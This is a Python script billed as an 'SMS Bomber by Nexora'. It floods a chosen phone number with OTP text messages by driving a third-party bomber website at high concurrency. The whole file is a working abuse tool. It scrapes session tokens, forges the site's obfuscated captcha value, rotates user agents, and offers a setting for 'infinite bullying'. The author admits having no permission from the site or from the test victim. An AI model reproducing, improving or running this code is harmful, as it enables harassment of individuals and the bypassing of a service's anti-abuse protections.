#This script does't directly send otp to people rather I just used the website of a popular bomber. it was slow and sent like 30 sms in 67 eons so this script uses black magic and baby oil to crank those numbers to 1.1k in 90 seconds. I am not gonna pretend i recieved permission from the website or the poor soul i used as a test subject to send a gazillion sms 



import asyncio
import aiohttp
import base64
import json
import re
import random
import time
import sys
import os


# Configuration

TARGET_MOBILE = "9891437467" # dummy

COUNTRY_CODE = "91"

NUM_THREADS = 40 # dont just put it to 64 integer limit. If your internet is good af then crank it up of not then dont. just check active threads, if its fluctuating then lower it

MAX_TARGET = 1000 # set 0 for infinite bullying


CYAN = "\033[36m"
YELLOW = "\033[33m"
GREEN = "\033[32m"
RED = "\033[31m"
MAGENTA = "\033[35m"
DIM = "\033[2m"
BOLD = "\033[1m"
RESET = "\033[0m"
HOME = "\033[H"
CLEAR_SCREEN = "\033[2J"
CLEAR_LINE = "\033[K"
CLEAR_DOWN = "\033[J" 
HIDE_CURSOR = "\033[?25l"
SHOW_CURSOR = "\033[?25h"
status_data = {}
persistent_total = 0
start_time = time.time()
stop_engine = False
UA_LIST = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (X11; Linux x86_64) Chrome/120.0.0.0 Safari/537.36"
]
def manav_encrypt(key_bytes):
    if isinstance(key_bytes, str):
        key_bytes = key_bytes.encode('latin-1')
    xor_bytes = bytes([b ^ 0x33 for b in key_bytes])
    return base64.b64encode(base64.b64encode(xor_bytes[::-1])).decode()
def simple_decrypt_to_bytes(encoded_text):
    try:
        return base64.b64decode(encoded_text[::-1])[::-1]
    except:
        return b"9AlUnpfQSt7yHQaaqzDcgGimY"
async def fetch_worker_token(session, url):
    try:
        headers = {'User-Agent': random.choice(UA_LIST)}
        async with session.get(url, headers=headers, timeout=8) as resp:
            html = await resp.text()
            match = re.search(r'name="_token" value="(.*?)"', html)
            return match.group(1) if match else None
    except:
        return None
def display_ui():
    elapsed = max(1, int(time.time() - start_time))
    rps = round(persistent_total / elapsed, 1)
    active_count = sum(1 for info in status_data.values() if "ACTIVE" in info['status'])
    margin = " " * 10
    line_width = 45
    output = HOME # basically hell after this for 20 lines
    output += f"\n{margin}{BOLD}{CYAN}              SMS Bomber by Nexora{RESET}{CLEAR_LINE}\n"
    output += f"{margin}             TARGET: {BOLD}{YELLOW}{TARGET_MOBILE}{RESET} ({MAX_TARGET if MAX_TARGET > 0 else '∞'}){CLEAR_LINE}\n"
    output += f"{margin}{DIM}{'━' * line_width}{RESET}{CLEAR_LINE}\n"
    output += f"{margin}{BOLD}{'ID':<4} | {'Hits':<10} | {'Worker Status'}{RESET}{CLEAR_LINE}\n"
    output += f"{margin}{DIM}{'━' * line_width}{RESET}{CLEAR_LINE}\n"
    for tid in sorted(status_data.keys())[:10]:
        info = status_data.get(tid, {"total_worker_sent": 0, "status": "Ready"})
        stat = info['status']
        hits = f"{GREEN}{info['total_worker_sent']:<10}{RESET}"
        output += f"{margin}{DIM}{tid:02d}{RESET}   | {hits} | {stat}{CLEAR_LINE}\n"
    output += f"{margin}{DIM}{'━' * line_width}{RESET}{CLEAR_LINE}\n"
    if MAX_TARGET > 0 and persistent_total >= MAX_TARGET:
        summary_color = GREEN
        status_text = f"{BOLD}{GREEN}✔ Complete {RESET}"
    else:
        summary_color = YELLOW
        status_text = f"RPS: {CYAN}{rps}{RESET}"
    summary = f"TOTAL: {BOLD}{summary_color}{persistent_total}{RESET} ({YELLOW}{elapsed}s{RESET}) | {status_text}"
    output += f"{margin}{summary}{CLEAR_LINE}\n"
    output += f"{margin}THREADS: {NUM_THREADS} | ACTIVE: {GREEN}{active_count}{RESET}{CLEAR_LINE}\n"
    output += CLEAR_DOWN 
    sys.stdout.write(output)
    sys.stdout.flush()
async def sms_worker(thread_id, target_no, connector):
    global persistent_total, stop_engine
    url = "https://mytoolstown.com/smsbomber/" # victim bruh
    status_data[thread_id] = {"total_worker_sent": 0, "status": f"{DIM}Ready{RESET}"}
    base_headers = {'X-Requested-With': 'XMLHttpRequest', 'Referer': url, 'Connection': 'keep-alive'}
    try:
        async with aiohttp.ClientSession(connector=connector, connector_owner=False) as session:
            current_key = "9AlUnpfQSt7yHQaaqzDcgGimY".encode('latin-1')
            while not stop_engine:
                if MAX_TARGET > 0 and persistent_total >= MAX_TARGET:
                    stop_engine = True
                    break
                token = await fetch_worker_token(session, url)
                if not token:
                    status_data[thread_id]['status'] = f"{RED}●{RESET} {YELLOW}Token Fail{RESET}"
                    await asyncio.sleep(random.uniform(1, 2))
                    continue
                session_iteration = 0
                while session_iteration < 200 and not stop_engine:
                    if MAX_TARGET > 0 and persistent_total >= MAX_TARGET:
                        stop_engine = True
                        break
                    payload = {
                        'country_code': COUNTRY_CODE, 'mobno': target_no, 'count': '200',
                        '_token': token, 'sent_count': str(session_iteration),
                        'wait_sec': '0', 'captcha': manav_encrypt(current_key)
                    }
                    headers = base_headers.copy()
                    headers['User-Agent'] = random.choice(UA_LIST)
                    try:
                        async with session.post(url, data=payload, headers=headers, timeout=6) as resp:
                            if resp.status != 200:
                                status_data[thread_id]['status'] = f"{RED}● Err {resp.status}{RESET}"
                                break
                            raw_data = await resp.read()
                            try:
                                decoded_json = json.loads(base64.b64decode(raw_data[::-1]).decode())
                                if decoded_json.get('status') == 2:
                                    session_iteration += 1
                                    persistent_total += 1
                                    status_data[thread_id].update({
                                        'total_worker_sent': status_data[thread_id]['total_worker_sent'] + 1,
                                        'status': f"{BOLD}{GREEN}● ACTIVE{RESET}"
                                    })
                                    new_k = decoded_json.get('new')
                                    if new_k: current_key = simple_decrypt_to_bytes(new_k)
                                else:
                                    status_data[thread_id]['status'] = f"{RED}● Refused{RESET}"
                                    break
                            except:
                                status_data[thread_id]['status'] = f"{MAGENTA}● Decode Err{RESET}"
                                break
                    except:
                        status_data[thread_id]['status'] = f"{BOLD}{RED}● RETRY{RESET}"
                        await asyncio.sleep(0.1)
                        continue
                    await asyncio.sleep(random.uniform(0.01, 0.03))
    except asyncio.CancelledError:
        pass
async def main():
    global stop_engine
    sys.stdout.write(CLEAR_SCREEN + HOME + HIDE_CURSOR)
    sys.stdout.flush()
    connector = aiohttp.TCPConnector(limit=NUM_THREADS, use_dns_cache=True)
    tasks = [asyncio.create_task(sms_worker(i, TARGET_MOBILE, connector)) for i in range(NUM_THREADS)]
    try:
        while not stop_engine:
            display_ui()
            await asyncio.sleep(0.3)
        display_ui()
        sys.stdout.write(f"\n{' ' * 10}{BOLD}{GREEN}Target Reached: {MAX_TARGET} SMS sent.{RESET}\n")
    finally:
        stop_engine = True
        for task in tasks:
            task.cancel()
        await asyncio.gather(*tasks, return_exceptions=True)
        await connector.close()
        sys.stdout.write(SHOW_CURSOR)
        sys.stdout.flush()
if __name__ == "__main__":
    try:
        if os.name == 'nt': 
            os.system('cls')
        asyncio.run(main())
    except (KeyboardInterrupt, RuntimeError):
        sys.stdout.write(f"\n{SHOW_CURSOR}{RED}Engine Stopped Manually.{RESET}\n")
